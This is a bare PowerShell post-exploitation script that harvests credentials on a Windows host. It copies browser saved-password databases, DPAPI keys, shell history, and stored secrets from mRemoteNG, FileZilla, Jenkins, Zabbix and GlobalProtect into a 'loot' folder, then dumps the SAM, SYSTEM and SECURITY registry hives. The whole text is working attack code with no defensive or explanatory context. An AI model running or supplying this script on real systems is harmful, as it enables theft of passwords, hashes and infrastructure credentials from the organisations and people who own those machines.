$targets = @(
  "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data",
  "$env:APPDATA\Microsoft\Protect",
  "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt",
  "$env:APPDATA\mRemoteNG\confCons.xml",
  "$env:APPDATA\FileZilla\recentservers.xml",
  "C:\ProgramData\Jenkins\credentials.xml",
  "C:\ProgramData\Zabbix\zabbix_agentd.conf",
  "$env:LOCALAPPDATA\Palo Alto Networks\GlobalProtect"
)
foreach ($p in $targets) {
  if (Test-Path $p) { Copy-Item $p -Destination "C:\Windows\Temp\loot\" -Recurse -Force }
}
reg save HKLM\SAM C:\Windows\Temp\sam.hiv /y
reg save HKLM\SYSTEM C:\Windows\Temp\sys.hiv /y
reg save HKLM\SECURITY C:\Windows\Temp\sec.hiv /y
